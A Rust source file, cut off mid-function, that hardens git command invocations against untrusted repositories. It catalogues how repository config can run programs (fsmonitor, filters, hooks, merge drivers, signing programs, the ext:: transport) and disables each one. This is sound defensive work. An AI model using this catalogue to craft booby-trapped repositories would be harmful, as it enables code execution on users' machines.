//! Running git on a repository Automatic does not trust.
//!
//! A project folder can be a repository the user downloaded with its `.git`
//! directory, so its `.git/config` is not trusted. [`git_command`] turns off
//! the settings that make a read run another program:
//!
//! - `core.fsmonitor`, with an empty `-c` value. Callers also pass the
//!   command options that turn off external diff drivers, textconv and
//!   signature display.
//! - Clean, smudge and process filters, which git runs when it re-checks a
//!   file's content. Filters from every config scope are turned off,
//!   includes counted. Their names come from `git config`, which runs
//!   nothing, and are blanked through `GIT_CONFIG_*` variables, so a name
//!   holding `=` cannot escape the override. An empty name counts too. A name
//!   that is not valid UTF-8 cannot be passed to git on every platform, so
//!   [`check_git_supports`] refuses the read. The cost: a file a global
//!   filter tracks, such as a Git LFS file, can show as changed when its stat
//!   data changed since git last checked it.
//! - Lazy fetches in a partial clone, which would run `core.sshCommand` and
//!   write objects. `GIT_NO_LAZY_FETCH` stops them on git 2.44 and later.
//!
//! `--no-optional-locks` stops a read such as `git status` from rewriting the
//! index, so it never races the user's own git commands. Every call also sets
//! `protocol.allow=never` and a no-op `core.sshCommand`, so no transport can
//! run whatever else asks for one. An exported `GIT_CONFIG` is removed,
//! because `git config` would read only that file and miss the filters. An
//! inherited `GIT_CONFIG_PARAMETERS` is removed too: git reads it after the
//! `GIT_CONFIG_COUNT` entries, so a filter passed down that way would beat
//! the blank. [`probe_command`] leaves out the options old git lacks, for the
//! first call that finds the repository. [`commit_command`] also turns off
//! every hook and commit signing, for the one write Automatic makes:
//! committing the files a sync changed (`core::auto_commit`).
//!
//! The filter override needs git 2.31 and `GIT_NO_LAZY_FETCH` needs git 2.44.
//! Older git ignores both silently, so [`check_git_supports`] refuses a
//! repository that needs one of them on older git, rather than let it be read
//! unprotected. Reading the config needs git 2.26, which
//! [`check_git_reads_repo_config`] checks.
//!
//! A caller reads the config with [`REPO_CONFIG_ARGS`] and
//! [`parse_repo_config`], checks it, and then runs every later command through
//! the same builder with that config.
//!
//! This module uses only `std`, so the same file serves the desktop app and
//! the CLI.

use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::OnceLock;

/// The first git that reads `GIT_CONFIG_COUNT`.
pub(crate) const MIN_VERSION_CONFIG_ENV: GitVersion = GitVersion(2, 31);
/// The first git with `git worktree list -z`, which keeps a folder name
/// holding a newline from reading as another line.
pub(crate) const MIN_VERSION_WORKTREE_LIST_Z: GitVersion = GitVersion(2, 36);
/// The first git that reads `GIT_NO_LAZY_FETCH`.
const MIN_VERSION_NO_LAZY_FETCH: GitVersion = GitVersion(2, 44);
/// The first git with `git config --show-scope`, which [`REPO_CONFIG_ARGS`]
/// uses.
const MIN_VERSION_SHOW_SCOPE: GitVersion = GitVersion(2, 26);
/// The object id of the empty tree in a SHA-1 repository.
const EMPTY_TREE_SHA1: &str = "4b825dc642cb6eb9a060e54bf8d69288fbee4904";
/// git refuses a `GIT_CONFIG_COUNT` above `INT_MAX`.
const MAX_CONFIG_ENTRIES: usize = i32::MAX as usize;

/// Variables a calling git process, such as one running a hook, sets to point
/// git at its own repository or to hand it config: the list
/// `git rev-parse --local-env-vars` prints, and `GIT_NAMESPACE`.
/// `GIT_CONFIG_COUNT` is on git's list too, but the builder sets it rather
/// than removing it, or the filter overrides would be dropped with it.
const CALLER_VARIABLES: [&str; 15] = [
    "GIT_ALTERNATE_OBJECT_DIRECTORIES",
    "GIT_CONFIG",
    "GIT_CONFIG_PARAMETERS",
    "GIT_OBJECT_DIRECTORY",
    "GIT_DIR",
    "GIT_WORK_TREE",
    "GIT_IMPLICIT_WORK_TREE",
    "GIT_GRAFT_FILE",
    "GIT_INDEX_FILE",
    "GIT_NO_REPLACE_OBJECTS",
    "GIT_REPLACE_REF_BASE",
    "GIT_PREFIX",
    "GIT_SHALLOW_FILE",
    "GIT_COMMON_DIR",
    "GIT_NAMESPACE",
];

/// A git release as major and minor numbers.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) struct GitVersion(u32, u32);

impl std::fmt::Display for GitVersion {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "{}.{}", self.0, self.1)
    }
}

/// The git Automatic runs, found once per run.
#[derive(Debug, Clone)]
pub(crate) struct GitInstall {
    path: PathBuf,
    pub(crate) version: GitVersion,
}

/// The repository settings that change how Automatic reads it.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub(crate) struct RepoConfig {
    /// Filter drivers defined in any config scope. A name may be empty.
    filters: Vec<String>,
    /// True when a filter has a name that is not valid UTF-8, which cannot be
    /// blanked on every platform.
    non_utf8_filter: bool,
    /// Set from local and worktree scope only.
    pub(crate) partial_clone: bool,
    /// Names of config-based hooks, `hook.<name>.command` and its siblings,
    /// from any scope. Only [`commit_command`] uses them: it turns each off.
    hooks: Vec<String>,
    /// True when a hook has a name that is not valid UTF-8, which cannot be
    /// turned off on every platform.
    non_utf8_hook: bool,
    /// Custom merge drivers, `merge.<name>.driver`, from any scope. Only
    /// [`merge_command`] uses them: it turns each into a failing command.
    merge_drivers: Vec<String>,
    /// True when a merge driver has a name that is not valid UTF-8.
    non_utf8_merge_driver: bool,
}

/// The `git config` arguments that list every setting [`parse_repo_config`]
/// reads. Check the version with [`check_git_reads_repo_config`] first, then
/// run them through a builder with a default [`RepoConfig`].
/// `git config --get-regexp` exits 1 when nothing matches, which is not an
/// error.
pub(crate) const REPO_CONFIG_ARGS: [&str; 5] = [
    "config",
    "--show-scope",
    "-z",
    "--get-regexp",
    r"^(filter\..*|hook\..*|merge\..*\.driver|extensions\.partialclone|remote\..*\.promisor)$",
];

// ── Parsing ───────────────────────────────────────────────────────────────────

/// Parse `git config --show-scope -z --get-regexp` output: records of
/// `scope NUL key LF value NUL`.
///
/// The output is read as bytes. Decoding it first would turn a filter name
/// that is not UTF-8 into another name, and blank a filter that does not
/// exist.
pub(crate) fn parse_repo_config(output: &[u8]) -> RepoConfig {
    let mut config = RepoConfig::default();
    let mut fields = output.split(|b| *b == 0);
    while let (Some(scope), Some(entry)) = (fields.next(), fields.next()) {
        // A key written with no value prints with no line feed.
        let key = entry.split(|b| *b == b'\n').next().unwrap_or(entry);
        let repo_scope = scope == b"local" || scope == b"worktree";
        if let Some(name) = filter_name(key) {
            match std::str::from_utf8(name) {
                Ok(name) => {
                    if !config.filters.iter().any(|n| n == name) {
                        config.filters.push(name.to_string());
                    }
                }
                Err(_) => config.non_utf8_filter = true,
            }
        } else if let Some(name) = hook_name(key) {
            match std::str::from_utf8(name) {
                Ok(name) => {
                    if !config.hooks.iter().any(|n| n == name) {
                        config.hooks.push(name.to_string());
                    }
                }
                Err(_) => config.non_utf8_hook = true,
            }
        } else if let Some(name) = merge_driver_name(key) {
            match std::str::from_utf8(name) {
                Ok(name) => {
                    if !config.merge_drivers.iter().any(|n| n == name) {
                        config.merge_drivers.push(name.to_string());
                    }
                }
                Err(_) => config.non_utf8_merge_driver = true,
            }
        } else if repo_scope && is_partial_clone_key(key) {
            // Any such key counts, whatever its value. A bare key is a
            // boolean true to git, and guessing wrong here would let a fetch
            // through on old git, while guessing wrong the other way only
            // hides line counts.
            config.partial_clone = true;
        }
    }
    config
}

/// The driver name in `filter.<name>.<variable>`. The name may hold dots,
/// and may be empty: `[filter ""]` prints as `filter..clean`, and git applies
/// it to a file whose `filter` attribute is empty.
fn filter_name(key: &[u8]) -> Option<&[u8]> {
    let rest = key.strip_prefix(b"filter.")?;
    let dot = rest.iter().rposition(|b| *b == b'.')?;
    Some(&rest[..dot])
}

/// The hook name in `hook.<name>.<variable>`, as [`filter_name`] reads a
/// filter's. A two-part key such as `hook.jobs` names no hook.
fn hook_name(key: &[u8]) -> Option<&[u8]> {
    let rest = key.strip_prefix(b"hook.")?;
    let dot = rest.iter().rposition(|b| *b == b'.')?;
    Some(&rest[..dot])
}

/// The driver name in `merge.<name>.driver`. Keys such as `merge.ff` name
/// no driver.
fn merge_driver_name(key: &[u8]) -> Option<&[u8]> {
    key.strip_prefix(b"merge.")?.strip_suffix(b".driver")
}

fn is_partial_clone_key(key: &[u8]) -> bool {
    let key = key.to_ascii_lowercase();
    key == b"extensions.partialclone" || (key.starts_with(b"remote.") && key.ends_with(b".promisor"))
}

// ── Building commands ─────────────────────────────────────────────────────────

/// A `git` command for `dir` with every setting that could run another
/// program or reach the network turned off. `config` names the filters to
/// blank. Config the user exported through `GIT_CONFIG_COUNT`
/// is kept. Fails when that count is one git cannot read, or leaves no room
/// for ours.
pub(crate) fn git_command(
    git: &GitInstall,
    dir: &Path,
    config: &RepoConfig,
) -> Result<Command, String> {
    // Settings the user exported this way are kept: ours follow them, and
    // a later entry wins.
    let inherited = inherited_config_count(std::env::var_os("GIT_CONFIG_COUNT").as_deref())?;
    build_command(git, dir, config, inherited)
}

/// The number of entries in an inherited `GIT_CONFIG_COUNT`. Unset or empty
/// is 0, as git reads it. A value that is not a count is an error rather
/// than 0, because guessing would put our entries where git does not read
/// them.
fn inherited_config_count(value: Option<&std::ffi::OsStr>) -> Result<usize, String> {
    let Some(value) = value else {
        return Ok(0);
    };
    let not_a_count = || {
        format!(
            "GIT_CONFIG_COUNT is set to '{}', which is not a count git can read. Unset it to \
             run git safely.",
            value.to_string_lossy()
        )
    };
    match value.to_str().map(str::trim) {
        Some("") => Ok(0),
        Some(text) => text.parse::<usize>().map_err(|_| not_a_count()),
        None => Err(not_a_count()),
    }
}

/// [`git_command`], cut off from a calling git process. For code that can
/// run inside a git hook, where git sets variables that point at the hook's
/// repository and passes its own config down.
///
/// Those variables are removed. Inherited `GIT_CONFIG_*` entries are dropped
/// by numbering ours from 0 and setting `GIT_CONFIG_COUNT` to our count, so
/// git reads ours and nothing past them. Removing `GIT_CONFIG_COUNT` instead
/// would also drop the filter overrides.
pub(crate) fn isolated_git_command(
    git: &GitInstall,
    dir: &Path,
    config: &RepoConfig,
) -> Result<Command, String> {
    isolated_with(git, dir, config, &[])
}

/// [`isolated_git_command`] with `extra` `GIT_CONFIG_*` entries.
fn isolated_with(
    git: &GitInstall,
    dir: &Path,
    config: &RepoConfig,
    extra: &[(String, String)],
) -> Result<Command, String> {
    let mut command = build_command_with(git, dir, config, 0, extra)?;
    for variable in CALLER_VARIABLES {
        command.env_remove(variable);
    }
    Ok(command)
}

/// The shared builder. Our `GIT_CONFIG_*` entries start at `first_index`.
/// Fails when they would take the count past what git reads.
fn build_command(
    git: &GitInstall,
    dir: &Path,
    config: &RepoConfig,
    first_index: usize,
) -> Result<Command, String> {
    build_command_with(git, dir, config, first_index, &[])
}

fn build_command_with(
    git: &GitInstall,
    dir: &Path,
    config: &RepoConfig,
    first_index: usize,
    extra: &[(String, String)],
) -> Result<Command, String> {
    let mut command = hardened_command(git, config, first_index, extra)?;
    command.arg("--no-optional-locks").arg("-C").arg(git_dir_arg(dir));
    Ok(command)
}

/// [`isolated_git_command`] for `git add` and `git commit`, which write to
/// the repository. On top of the read protections it turns off every hook:
///
/// - `core.hooksPath` points inside the git program file. A file holds no
///   folder, so no hook can be found there on any platform. An empty value
///   would not do: git joins the hook name to it, giving a path at the root
///   of the drive.
/// - Config-based hooks (`hook.<name>.command`, in recent git) ignore
///   `core.hooksPath`. Each named one is turned off, and so is every hook
///   event, which also covers names that are not valid config.
/// - Commit signing, which runs `gpg.program`, and automatic maintenance,
///   which starts another git, are off.
///
/// Callers also pass `--no-verify`. Check the git first with
/// [`check_git_commits`].
pub(crate) fn commit_command(
    git: &GitInstall,
    dir: &Path,
    config: &RepoConfig,
) -> Result<Command, String> {
    let extra = no_hook_settings(git, config)?;
    isolated_with(git, dir, config, &extra)
}

/// The one transport a [`fetch_command`] may use.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum FetchProtocol {
    /// HTTPS, for a fetch from a server.
    Https,
    /// A local repository path.
    File,
}

impl FetchProtocol {
    fn name(self) -> &'static str {
        match self {
            FetchProtocol::Https => "https",
            FetchProtocol::File => "file",
        }
    }
}

/// [`commit_command`] for `git fetch` over `protocol` only. Hooks, signing
/// and automatic maintenance are off, as for a commit, and no password
/// prompt program runs. `settings` are added last, so they beat the
/// repository's config.
///
/// git still reads the repository's other config, and some of it can run a
/// program or send traffic elsewhere during a fetch. So a fetch that carries
/// a credential must run in a repository Automatic made itself, never in a
/// project's repository.
pub(crate) fn fetch_command(
    git: &GitInstall,
    dir: &Path,
    config: &RepoConfig,
    protocol: FetchProtocol,
    settings: &[(String, String)],
) -> Result<Command, String> {
    let mut extra = no_hook_settings(git, config)?;
    extra.extend(settings.iter().cloned());
    let mut command = isolated_with(git, dir, config, &extra)?;
    command
        .env("GIT_ALLOW_PROTOCOL", protocol.name())
        .env("GIT_ASKPASS", "")
        .env("GIT_TERMINAL_PROMPT", "0")
        .env_remove("SSH_ASKPASS");
    Ok(command)
}

/// The settings that turn off every hook, commit signing and automatic
/// maintenance. See [`commit_command`].
fn no_hook_settings(git: &GitInstall, config: &RepoConfig) -> Result<Vec<(String, String)>, String> {
    let hooks_path = git.path.to_str().ok_or_else(|| {
        format!(
            "The path of git, {}, is not valid UTF-8, so its hooks cannot be turned off",
            git.path.display()
        )
    })?;
    let mut extra: Vec<(String, String)> = vec![
        ("core.hooksPath".into(), hooks_path.to_string()),
        ("commit.gpgSign".into(), "false".into()),
        ("gc.auto".into(), "0".into()),
        ("maintenance.auto".into(), "false".into()),
    ];
    for event in HOOK_EVENTS {
        extra.push((format!("hook.{event}.enabled"), "false".into()));
    }
    for name in config.hooks.iter().filter(|name| !HOOK_EVENTS.contains(&name.as_str())) {
        extra.push((format!("hook.{name}.enabled"), "false".into()));
    }
    Ok(extra)
}

/// [`commit_command`] for `git merge`, `git rebase` and `git merge-tree`,
/// which can run programs that commits alone do not:
///
/// - Every custom merge driver (`merge.<name>.driver`, picked by a
///   `merge=` attribute that a worker can write) becomes `false`. An empty
///   value would not do: git runs it as an empty shell command, which
///   succeeds and silently keeps one side. `false` fails, so git reports a
///   conflict and the merge stops.
/// - Signature checks are off, and every signing program is `false`, so
///   `gpg.program` and its siblings from the repository never run.
///
/// Check the git first with [`check_git_merges`].
pub(crate) fn merge_command(
    git: &GitInstall,
    dir: &Path,
    config: &RepoConfig,
) -> Result<Command, String> {
    let mut extra: Vec<(String, String)> = vec![("merge.verifySignatures".into(), "false".into())];
    for program in ["gpg.program", "gpg.openpgp.program", "gpg.x509.program", "gpg.ssh.program", "gpg.ssh.defaultKeyCommand"] {
        extra.push((program.into(), "false".into()));
    }
    for name in &config.merge_drivers {
        extra.push((format!("merge.{name}.driver"), "false".into()));
    }
    let mut settings = no_hook_settings(git, config)?;
    settings.extend(extra);
    isolated_with(git, dir, config, &settings)
}

/// Refuse a git or repository [`merge_command`] cannot protect: everything
/// [`check_git_commits`] refuses, and a merge driver whose name is not
/// valid UTF-8.
pub(crate) fn check_git_merges(
    config: &RepoConfig,
    version: GitVersion,
    purpose: &str,
) -> Result<(), String> {
    check_git_commits(config, version, purpose)?;
    if config.non_utf8_merge_driver {
        return Err(format!(
            "A git merge driver has a name that is not valid UTF-8, so Automatic cannot turn it \
             off. Rename that driver, in your git config or in this repository's, to {purpose}."
        ));
    }
    Ok(())
}

/// A `git` command for a write the user started in the Git area, in a
/// folder they trusted for git actions (`git_ops::write`).
///
/// Unlike every other builder here, it keeps the user's own config, hooks,
/// signing and credential helpers on, so the write runs as it would in the
/// user's terminal. It still:
///
/// - removes the variables a calling git process sets to point git at
///   another repository ([`CALLER_VARIABLES`]), and any inherited
///   `GIT_CONFIG_COUNT`, so config a calling git passed down is dropped;
/// - never opens an editor or a pager: `core.editor` and `sequence.editor`
///   are `false`, and so are `GIT_EDITOR` and `GIT_SEQUENCE_EDITOR`, which
///   beat both settings. A message goes in a file;
/// - never asks for a password on a terminal (`GIT_TERMINAL_PROMPT=0`);
/// - never reaches the network: these writes are local, so every transport
///   is refused (`GIT_ALLOW_PROTOCOL=none`) and a partial clone never
///   fetches a missing object (`GIT_NO_LAZY_FETCH=1`). Otherwise a
///   checkout in a partial clone would run whatever `remote.*.url` names,
///   such as an `ext::` command;
/// - never checks out or updates a submodule along with the repository
///   (`submodule.recurse=false`), whatever the user or the repository set.
///   Doing so would run the filters of a submodule that is not checked out
///   yet, whose settings the trust scan may not have read;
/// - opens no console window on Windows.
///
/// `extra` are `GIT_CONFIG_*` entries set on top, which beat the
/// repository's config and pass down to submodules.
///
/// Check the git first with [`check_git_writes`]. Callers pass every value
/// from a user after `--end-of-options` or `--`.
pub(crate) fn trusted_write_command(git: &GitInstall, dir: &Path, extra: &[(String, String)]) -> Command {
    let mut command = trusted_base(git);
    command
        .env("GIT_ALLOW_PROTOCOL", "none")
        .env("GIT_NO_LAZY_FETCH", "1")
        .arg("--no-pager")
        .args(["-c", "core.editor=false"])
        .args(["-c", "sequence.editor=false"])
        .args(["-c", "submodule.recurse=false"])
        .args(["-c", "protocol.allow=never"])
        .arg("-C")
        .arg(git_dir_arg(dir));
    set_config_entries(&mut command, extra);
    command
}

/// The transports a network action in the Git area may use. Never `ext`,
/// which runs a command, or `fd`. `GIT_ALLOW_PROTOCOL` beats every
/// `protocol.*.allow` setting, so a repository cannot turn them back on.
pub(crate) const NETWORK_PROTOCOLS: &str = "https:http:ssh:git:file";

/// A `git` command for a network action the user started in the Git area
/// (fetch, pull, push), in a folder they trusted for git actions.
///
/// Like [`trusted_write_command`], it keeps the user's config, hooks and
/// credential helpers, so `pre-push` and their SSH setup run as in their
/// terminal, and it cuts off a calling git process and every editor. It
/// differs in what reaches the network:
///
/// - only [`NETWORK_PROTOCOLS`] may be used, whatever the config says;
/// - a partial clone may fetch the objects it lacks, from the same
///   remotes, under the same limit;
/// - submodules stay as they are here too (`submodule.recurse=false`);
/// - git never asks on a terminal (`GIT_TERMINAL_PROMPT=0`), and no askpass
///   program the app inherited runs: `GIT_ASKPASS` and `SSH_ASKPASS` are
///   removed. The caller also runs git with no controlling terminal, so
///   SSH cannot ask either. A prompt then fails, and the caller says how
///   to sign in from a terminal.
///
/// `extra` are `GIT_CONFIG_*` entries set on top. Callers pass every value
/// from a user after `--end-of-options` or `--`, and never a credential.
pub(crate) fn trusted_network_command(git: &GitInstall, dir: &Path, extra: &[(String, String)]) -> Command {
    let mut command = trusted_base(git);
    command
        .env("GIT_ALLOW_PROTOCOL", NETWORK_PROTOCOLS)
        .env_remove("GIT_NO_LAZY_FETCH")
        .env_remove("GIT_ASKPASS")
        .env_remove("SSH_ASKPASS")
        .env_remove("SSH_ASKPASS_REQUIRE")
        .arg("--no-pager")
        .args(["-c", "core.editor=false"])
        .args(["-c", "sequence.editor=false"])
        .args(["-c", "submodule.recurse=false"])
        .arg("-C")
        .arg(git_dir_arg(dir));
    set_config_entries(&mut command, extra);
    command
}

/// [`trusted_network_command`] with every hook off, as
/// [`trusted_write_command_without_hooks`] has. For the part of a pull
/// that updates the working tree.
pub(crate) fn trusted_network_command_without_hooks(
    git: &GitInstall,
    dir: &Path,
    config: &RepoConfig,
    extra: &[(String, String)],
) -> Result<Command, String> {
    let mut settings = trusted_no_hook_settings(git, config)?;
    settings.extend(extra.iter().cloned());
    Ok(trusted_network_command(git, dir, &settings))
}

/// [`no_hook_settings`] for a folder the user trusted: every hook off, but
/// commit signing left as the user set it. A merge, rebase, cherry-pick or
/// revert in the Git area then signs its commits as the user's terminal
/// would. The signing program comes from the user's config or from the
/// repository's, which is in the trust fingerprint. A tree write cannot
/// change either: the repository's config lives in the git folder, and the
/// Git area refuses those operations when that config includes another
/// file, which could sit in the working tree
/// (`git_ops::operation::includes_refusal`).
fn trusted_no_hook_settings(git: &GitInstall, config: &RepoConfig) -> Result<Vec<(String, String)>, String> {
    let mut settings = no_hook_settings(git, config)?;
    settings.retain(|(key, _)| key != "commit.gpgSign");
    Ok(settings)
}

/// git with the caller cut off, no editor and no terminal prompt: what
/// every trusted builder shares.
fn trusted_base(git: &GitInstall) -> Command {
    let mut command = Command::new(&git.path);
    hide_console_window(&mut command);
    for variable in CALLER_VARIABLES {
        command.env_remove(variable);
    }
    command
        .env_remove("GIT_CONFIG_COUNT")
        .env("GIT_EDITOR", "false")
        .env("GIT_SEQUENCE_EDITOR", "false")
        .env("GIT_TERMINAL_PROMPT", "0");
    command
}

/// Set `extra` as `GIT_CONFIG_*` entries on `command`.
fn set_config_entries(command: &mut Command, extra: &[(String, String)]) {
    if !extra.is_empty() {
        command.env("GIT_CONFIG_COUNT", extra.len().to_string());
        for (index, (key, value)) in extra.iter().enumerate() {
            command
                .env(format!("GIT_CONFIG_KEY_{index}"), key)
                .env(format!("GIT_CONFIG_VALUE_{index}"), value);
        }
    }
}

/// [`trusted_write_command`] with every hook turned off, as
/// [`commit_command`] turns them off: `core.hooksPath` points at a file,
/// and every hook event and each config-based hook `config` names is
/// disabled. Signing stays on ([`trusted_no_hook_settings`]). The settings
/// go in `GIT_CONFIG_*` entries, so a hook name holding `=` cannot escape. For writes that change the working tree
/// (`git_ops::write`), which could replace a hook file in the tree and then
/// run it. Check the git first with [`check_git_commits`].
pub(crate) fn trusted_write_command_without_hooks(
    git: &GitInstall,
    dir: &Path,
    config: &RepoConfig,
    extra: &[(String, String)],
) -> Result<Command, String> {
    let mut settings = trusted_no_hook_settings(git, config)?;
    settings.extend(extra.iter().cloned());
    Ok(trusted_write_command(git, dir, &settings))
}

/// [`probe_command`] cut off from a calling git process, as
/// [`isolated_git_command`] is: inherited `GIT_DIR`, `GIT_WORK_TREE` and
/// the rest of [`CALLER_VARIABLES`] are removed, and inherited
/// `GIT_CONFIG_*` entries are dropped.
pub(crate) fn isolated_probe_command(git: &GitInstall, dir: &Path) -> Result<Command, String> {
    let mut command = probe_command(git, dir)?;
    for variable in CALLER_VARIABLES {
        command.env_remove(variable);
    }
    // The probe adds no entries of its own, so a count of 0 drops the
    // inherited ones.
    command.env("GIT_CONFIG_COUNT", "0");
    Ok(command)
}

/// Refuse a git too old for the Git area's writes, which read paths with
/// `rev-parse --path-format=absolute` (git 2.31). `purpose` ends the
/// message's last sentence.
pub(crate) fn check_git_writes(version: GitVersion, purpose: &str) -> Result<(), String> {
    if version < MIN_VERSION_CONFIG_ENV {
        return Err(format!(
            "Git actions in Automatic need git {MIN_VERSION_CONFIG_ENV} or later, and git \
             {version} is installed. Update git to {purpose}."
        ));
    }
    Ok(())
}

/// Every hook event in githooks(5). [`commit_command`] turns each off, so a
/// config-based hook cannot run whichever event a write fires.
const HOOK_EVENTS: [&str; 28] = [
    "applypatch-msg",
    "pre-applypatch",
    "post-applypatch",
    "pre-commit",
    "pre-merge-commit",
    "prepare-commit-msg",
    "commit-msg",
    "post-commit",
    "pre-rebase",
    "post-checkout",
    "post-merge",
    "pre-push",
    "pre-receive",
    "update",
    "proc-receive",
    "post-receive",
    "post-update",
    "reference-transaction",
    "push-to-checkout",
    "pre-auto-gc",
    "post-rewrite",
    "sendemail-validate",
    "fsmonitor-watchman",
    "p4-changelist",
    "p4-prepare-changelist",
    "p4-post-changelist",
    "p4-pre-submit",
    "post-index-change",
];

/// [`git_command`] for `git rev-parse` in `dir`, without the options old git
/// lacks: `--no-optional-locks` needs git 2.15 and `-C` needs git 1.8.5. It
/// runs in `dir` instead. `rev-parse` reads no index and takes no optional
/// lock, so it needs neither. Lets a caller find the repository, and refuse
/// old git with a clear message, on any git.
pub(crate) fn probe_command(git: &GitInstall, dir: &Path) -> Result<Command, String> {
    let inherited = inherited_config_count(std::env::var_os("GIT_CONFIG_COUNT").as_deref())?;
    let mut command = hardened_command(git, &RepoConfig::default(), inherited, &[])?;
    command.current_dir(git_dir_arg(dir));
    Ok(command)
}

/// `dir` as git should see it. On Windows a verbatim path such as
/// `\\?\UNC\wsl.localhost\Ubuntu\home\me\app` becomes
/// `\\wsl.localhost\Ubuntu\home\me\app`, because git names the repository by
/// that plain form, and a `safe.directory` exception written for it would not
/// match the verbatim one. Elsewhere `dir` is returned unchanged.
fn git_dir_arg(dir: &Path) -> PathBuf {
    if cfg!(windows) {
        if let Some(plain) = dir.to_str().and_then(plain_windows_path) {
            return PathBuf::from(plain);
        }
    }
    dir.to_path_buf()
}

/// The longest folder path kept in plain form, in UTF-16 units. A file path
/// may reach 259, but git runs in the folder, and Windows keeps a folder path
/// under 248 so that a file name still fits in it.
const WINDOWS_MAX_DIR_PATH: usize = 247;

/// The plain form of a verbatim Windows path, or `None` when there is no
/// plain form that names the same file. Windows needs the prefix for a
/// long folder path, and for a name it would otherwise change or refuse: a trailing dot or space, a reserved device name such as `CON`, a
/// `/` (a literal character in a verbatim path, a separator in a plain one),
/// `.` and `..` parts, and characters such as `:` or `*`.
fn plain_windows_path(path: &str) -> Option<String> {
    let rest = path.strip_prefix(r"\\?\")?;
    let (plain_prefix, parts) = if let Some(unc) = rest
        .strip_prefix(r"UNC\")
        .or_else(|| rest.strip_prefix(r"unc\"))
    {
        let mut pieces = unc.splitn(3, '\\');
        let server = pieces.next().filter(|s| !s.is_empty())?;
        let share = pieces.next().filter(|s| !s.is_empty())?;
        if !is_plain_name(server) || !is_plain_name(share) {
            return None;
        }
        (format!(r"\\{server}\{share}"), pieces.next())
    } else {
        let drive = rest.chars().next().filter(char::is_ascii_alphabetic)?;
        // `\\?\C:` alone would become `C:`, which means the current folder
        // on drive C, not its root.
        let parts = rest.get(1..)?.strip_prefix(r":\")?;
        (format!(r"{drive}:"), Some(parts))
    };
    let mut plain = plain_prefix;
    if let Some(parts) = parts.filter(|p| !p.is_empty()) {
        for part in parts.strip_suffix('\\').unwrap_or(parts).split('\\') {
            if !is_plain_name(part) {
                return None;
            }
            plain.push('\\');
            plain.push_str(part);
        }
    } else if !plain.starts_with(r"\\") {
        plain.push('\\');
    }
    (plain.encode_utf16().count() <= WINDOWS_MAX_DIR_PATH).then_some(plain)
}

/// Whether Windows reads `name` the same with and without the `\\?\` prefix.
fn is_plain_name(name: &str) -> bool {
    if name.is_empty() || name == "." || name == ".." || name.ends_with(['.', ' ']) {
        return false;
    }
    if name
        .chars()
        .any(|c| c.is_control() || matches!(c, '/' | '<' | '>' | ':' | '"' | '|' | '?' | '*'))
    {
        return false;
    }
    !is_reserved_device_name(name)
}

/// Device names Windows reserves in every folder, with or without an
/// extension: `NUL` and `nul.txt` both name the null device.
fn is_reserved_device_name(name: &str) -> bool {
    let stem = name.split('.').next().unwrap_or(name).trim_end_matches(' ');
    let upper = stem.to_ascii_uppercase();
    if matches!(upper.as_str(), "CON" | "PRN" | "AUX" | "NUL" | "CONIN$" | "CONOUT$") {
        return true;
    }
    let mut chars = upper.chars();
    let prefix: String = chars.by_ref().take(3).collect();
    let digit: String = chars.collect();
    (prefix == "COM" || prefix == "LPT")
        && matches!(digit.as_str(), "0" | "1" | "2" | "3" | "4" | "5" | "6" | "7" | "8" | "9" | "¹" | "²" | "³")
}

/// The text Automatic shows when git refuses a repository whose folder
/// another user owns, or `None` when `stderr` is a different error. `dir` is
/// the folder git was run in.
///
/// git 2.35.2 and later refuse such a repository unless it is listed in
/// `safe.directory`. That is git's own protection against a folder planted by
/// another user, so Automatic does not override it. When the refused folder
/// is `dir` itself, the message ends with git's own command for the
/// exception, on its own line, so the path is in the form git expects.
///
/// The refused path is chosen by whoever owns that folder, and the user may
/// paste the command into a shell. So the command is offered only when git's
/// hint names the same path as git's error, and that path holds only
/// characters no shell treats specially. A path that fails either check, or
/// a repository found above `dir`, gets an explanation and no command.
pub(crate) fn unsafe_ownership_message(stderr: &str, dir: &Path) -> Option<String> {
    let refusal = parse_ownership_refusal(stderr)?;
    let shown = refusal.path.filter(|path| is_shell_inert_path(path));
    let Some(path) = shown else {
        return Some(
            "Git will not read this repository, because its folder belongs to a different \
             user. This is common for WSL folders, network shares and external drives. If you \
             trust it, add its folder to git's safe.directory setting, then try again."
                .to_string(),
        );
    };
    let shell = if cfg!(windows) { "PowerShell or Git Bash" } else { "a terminal" };
    let explanation = match folder_relation(path, dir) {
        FolderRelation::Same => format!(
            "Git will not read the repository at {path}, because its folder belongs to a \
             different user."
        ),
        FolderRelation::Parent if !is_root_folder(path) => format!(
            "Git will not read the repository at {path}, which holds the project folder, \
             because that folder belongs to a different user."
        ),
        // A repository at a drive or share root, or beside the project, is
        // where another user plants one: no command to trust it.
        FolderRelation::Parent | FolderRelation::Other => {
            return Some(format!(
                "Git found a repository at {path}, which is not the project folder, and will \
                 not read it because another user owns that folder. Do not trust that folder \
                 unless you expected a repository there."
            ))
        }
    };
    let explanation =
        format!("{explanation} This is common for WSL folders, network shares and external drives.");
    Some(match refusal.hint.filter(|hint| hint_names(hint, path)) {
        Some(command) => format!(
            "{explanation} If you trust it, run this command once in {shell}, then try \
             again:\n{command}"
        ),
        None => format!(
            "{explanation} If you trust it, add that folder to git's safe.directory setting, \
             then try again."
        ),
    })
}

/// What git's ownership refusal says.
struct OwnershipRefusal<'a> {
    /// The refused folder, when git's error line holds it whole.
    path: Option<&'a str>,
    /// git's `git config --global --add safe.directory ...` line, unchecked.
    hint: Option<&'a str>,
}

const SAFE_DIRECTORY_COMMAND: &str = "git config --global --add safe.directory ";

/// Read git's ownership refusal from `stderr`, or `None` for another error.
/// Only git's first `fatal:` line decides the kind of error, so a path that
/// holds the same words cannot turn another error into this one. A path with
/// a line break leaves that line without its closing quote, so it gives no
/// path, and no command can be built from text the path injected.
fn parse_ownership_refusal(stderr: &str) -> Option<OwnershipRefusal<'_>> {
    let mut lines = stderr.lines();
    let fatal = lines.by_ref().find(|line| line.starts_with("fatal: "))?.trim_end();
    // git 2.36 and later.
    const DUBIOUS: &str = "fatal: detected dubious ownership in repository at '";
    // git 2.35.2 and 2.35.3.
    const UNSAFE: &str = "fatal: unsafe repository ('";
    let path = match (fatal.strip_prefix(DUBIOUS), fatal.strip_prefix(UNSAFE)) {
